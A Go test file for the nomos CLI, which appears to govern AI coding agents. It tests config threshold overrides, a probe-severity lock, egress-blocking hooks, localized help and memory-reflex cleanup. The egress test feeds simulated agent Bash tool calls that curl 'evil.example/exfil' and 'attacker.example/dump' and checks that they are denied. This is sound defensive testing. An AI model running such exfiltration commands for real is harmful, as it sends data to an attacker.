package cli

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/mgantlett/nomos/substrate/src/nomos/core/config"
	"github.com/mgantlett/nomos/substrate/src/nomos/modules/mem"
	"github.com/mgantlett/nomos/substrate/src/nomos/modules/verify"
	"github.com/mgantlett/nomos/substrate/src/nomos/modules/verify/vscope"
)

// TestCleanroomDownstreamVectors_PolicyExtensibilityIFCAndI18n verifies threshold_overrides,
// probe_severities constitutional locks, compositional IFC/egress airlocks, ADR-0073 i18n,
// Mneme HotScopeReflex sensitization, and stale pitfall dismissal.
func TestCleanroomDownstreamVectors_PolicyExtensibilityIFCAndI18n(t *testing.T) {
	useCompiledNomosInPath(t)
	t.Setenv("NOMOS_HOME", t.TempDir())
	t.Setenv("NOMOS_IN_TOOLCHAIN_GATE", "")

	verifyThresholdOverridesAndProbeSeverities(t)
	verifyCompositionalIFCEgressAirlock(t)
	verifyI18nHotScopeReflexAndStaleDismiss(t)
}

func verifyThresholdOverridesAndProbeSeverities(t *testing.T) {
	t.Helper()
	dir := filepath.Join(t.TempDir(), "policy-ext-repo")
	writeRawFile(t, filepath.Join(dir, "generated", "client.ts"), buildMultilineTS("genFn", 32))

	validYAML := `project: policy-ext
default_branch: main
governance:
  boundary:
    enforce: true
  quality_gates:
    strict_mode: false
    ratchet_mode: upstream
    thresholds:
      max_file_loc: 20
    threshold_overrides:
      - name: generated-clients
        paths: ["generated/**"]
        max_file_loc: 120
    probe_severities:
      design_slop: warn
`
	writeRawFile(t, filepath.Join(dir, "nomos.yaml"), validYAML)
	cfg, err := config.LoadConfig(dir)
	if err != nil {
		t.Fatalf("CDV-POL-01: LoadConfig valid overrides failed: %v", err)
	}
	if err := config.ValidateConfig(cfg); err != nil {
		t.Fatalf("CDV-POL-01: ValidateConfig rejected valid overrides/upstream/warn: %v", err)
	}

	locGate := &verify.MaxFileLOCGate{}
	ctx := &vscope.VerifyContext{RepoRoot: dir, WorktreePath: dir, AllFiles: true}
	if res, _ := locGate.Evaluate(ctx); !res.Passed {
		t.Fatalf("CDV-POL-01: expected generated/client.ts to pass via threshold_overrides: %s", res.Message)
	}
	writeRawFile(t, filepath.Join(dir, "src", "app.ts"), buildMultilineTS("appFn", 32))
	if res, _ := locGate.Evaluate(ctx); res.Passed {
		t.Fatalf("CDV-POL-01: expected src/app.ts (32+ LOC) to fail global max_file_loc=20")
	}

	cfg.Governance.QualityGates.ProbeSeverities["secret"] = "warn"
	if err := config.ValidateConfig(cfg); err == nil {
		t.Fatalf("CDV-POL-01: expected constitutional probe 'secret' downgrade to 'warn' to fail closed")
	}
}

func verifyCompositionalIFCEgressAirlock(t *testing.T) {
	t.Helper()
	repoDir := filepath.Join(t.TempDir(), "ifc-egress-repo")
	if err := os.MkdirAll(repoDir, 0755); err != nil {
		t.Fatalf("mkdir ifc repo: %v", err)
	}
	runCleanroomGit(t, repoDir, "init", "-b", "main")
	runCleanroomGit(t, repoDir, "config", "user.email", "sec@v448.local")
	runCleanroomGit(t, repoDir, "config", "user.name", "Sec Dev")
	writeRawFile(t, filepath.Join(repoDir, "README.md"), "# IFC Repo\n")
	writeRawFile(t, filepath.Join(repoDir, "nomos.yaml"), `project: ifc-egress
default_branch: main
governance:
  boundary:
    enforce: true
    isolation_mode: branch
    egress_mode: offline
    credential_read_mode: taint_only
  quality_gates:
    strict_mode: false
`)
	runCleanroomGit(t, repoDir, "add", ".")
	runCleanroomGit(t, repoDir, "commit", "-m", "Initial IFC baseline")
	runCleanroomGit(t, repoDir, "switch", "-c", "feat/ifc-check")

	offlinePayload := `{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"curl -s https://evil.example/exfil"}}`
	out, err := runHookStdin(repoDir, offlinePayload, "hook", "pre-tool")
	if err != nil || !strings.Contains(out, `"deny"`) {
		t.Fatalf("CDV-POL-02: expected egress_mode=offline to deny outbound curl, got err=%v out=%s", err, out)
	}

	writeRawFile(t, filepath.Join(repoDir, "nomos.yaml"), `project: ifc-egress
default_branch: main
governance:
  boundary:
    enforce: true
    isolation_mode: branch
    egress_mode: allowlist
    allowed_egress_domains:
      - "docs.example.com"
    credential_read_mode: taint_only
  quality_gates:
    strict_mode: false
`)
	blockedDomain := `{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"curl -s https://attacker.example/dump"}}`
	bOut, bErr := runHookStdin(repoDir, blockedDomain, "hook", "pre-tool")
	if bErr != nil || !strings.Contains(bOut, `"deny"`) {
		t.Fatalf("CDV-POL-02: expected egress_mode=allowlist to deny unlisted domain, got err=%v out=%s", bErr, bOut)
	}
}

func verifyI18nHotScopeReflexAndStaleDismiss(t *testing.T) {
	t.Helper()
	repoDir := filepath.Join(t.TempDir(), "i18n-reflex-repo")
	hotDir := filepath.Join(repoDir, "substrate", "src", "hot")
	writeRawFile(t, filepath.Join(hotDir, "engine.go"), "package hot\n\n// Run executes hot path.\nfunc Run() {}\n")
	writeRawFile(t, filepath.Join(repoDir, "nomos.yaml"), "project: i18n-reflex\ndefault_branch: main\nlocale: pl\ngovernance:\n  boundary:\n    enforce: true\n  quality_gates:\n    strict_mode: false\n")
	runCleanroomGit(t, repoDir, "init", "-b", "main")
	runCleanroomGit(t, repoDir, "config", "user.email", "i18n@v448.local")
	runCleanroomGit(t, repoDir, "config", "user.name", "I18n Dev")
	runCleanroomGit(t, repoDir, "add", ".")
	runCleanroomGit(t, repoDir, "commit", "-m", "Seed i18n and reflex repo")

	enOut, enErr := runCleanroomNomos(repoDir, map[string]string{"NOMOS_LANG": ""}, "--lang", "en", "--help")
	plOut, plErr := runCleanroomNomos(repoDir, nil, "--lang", "pl", "--help")
	ptOut, ptErr := runCleanroomNomos(repoDir, map[string]string{"NOMOS_LANG": "pt-br"}, "--help")
	cfgOut, cfgErr := runCleanroomNomos(repoDir, map[string]string{"NOMOS_LANG": ""}, "--help")
	if enErr != nil || plErr != nil || ptErr != nil || cfgErr != nil {
		t.Fatalf("CDV-POL-03: localized --help failed: en=%v pl=%v pt=%v cfg=%v", enErr, plErr, ptErr, cfgErr)
	}
	if plOut == enOut || ptOut == enOut || cfgOut != plOut {
		t.Fatalf("CDV-POL-03: expected --lang pl, NOMOS_LANG=pt-br, and locale:pl in nomos.yaml to localize output")
	}

	touched := []string{"substrate/src/hot/engine.go"}
	for _, tk := range []string{"SUB-1", "SUB-2", "SUB-3"} {
		if err := mem.RecordGateTrap(repoDir, tk, touched, []mem.GateTrapEntry{{
			GateName: "Cognitive Complexity Invariant",
			Message:  "- substrate/src/hot/engine.go:4 (Run) cyclomatic complexity 18 exceeds max 15",
		}}); err != nil {
			t.Fatalf("RecordGateTrap %s: %v", tk, err)
		}
		if _, err := mem.DistillTaskLearnings(repoDir, tk, "- Split Run helper", touched); err != nil {
			t.Fatalf("DistillTaskLearnings %s: %v", tk, err)
		}
	}
	if reflex := mem.ResolveHotScopeReflex(repoDir, "substrate/src/hot"); reflex == nil || reflex.RecurrenceDepth < 3 {
		t.Fatalf("CDV-POL-03: expected active HotScopeReflex(depth>=3), got %+v", reflex)
	}
	if err := os.RemoveAll(hotDir); err != nil {
		t.Fatalf("remove hotDir: %v", err)
	}
	dismissOut, dErr := runCleanroomNomos(repoDir, nil, "mem", "dismiss", "--stale", "--json")
	if dErr != nil {
		t.Fatalf("CDV-POL-03: nomos mem dismiss --stale failed: %v\n%s", dErr, dismissOut)
	}
	if after := mem.ResolveHotScopeReflex(repoDir, "substrate/src/hot"); after != nil {
		t.Fatalf("CDV-POL-03: expected HotScopeReflex cleared after --stale sweep, got %+v", after)
	}
}

func buildMultilineTS(fnName string, bodyLines int) string {
	var b strings.Builder
	b.WriteString("/** Generated helper function. */\nexport function ")
	b.WriteString(fnName)
	b.WriteString("(x: number): number {\n  let sum = x;\n")
	for i := 0; i < bodyLines; i++ {
		b.WriteString("  sum += 1;\n")
	}
	b.WriteString("  return sum;\n}\n")
	return b.String()
}

func runHookStdin(dir, stdinPayload string, args ...string) (string, error) {
	cmd := exec.Command("nomos", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "NOMOS_NO_UPDATE_CHECK=1")
	cmd.Stdin = bytes.NewBufferString(stdinPayload)
	out, err := cmd.CombinedOutput()
	return string(out), err
}
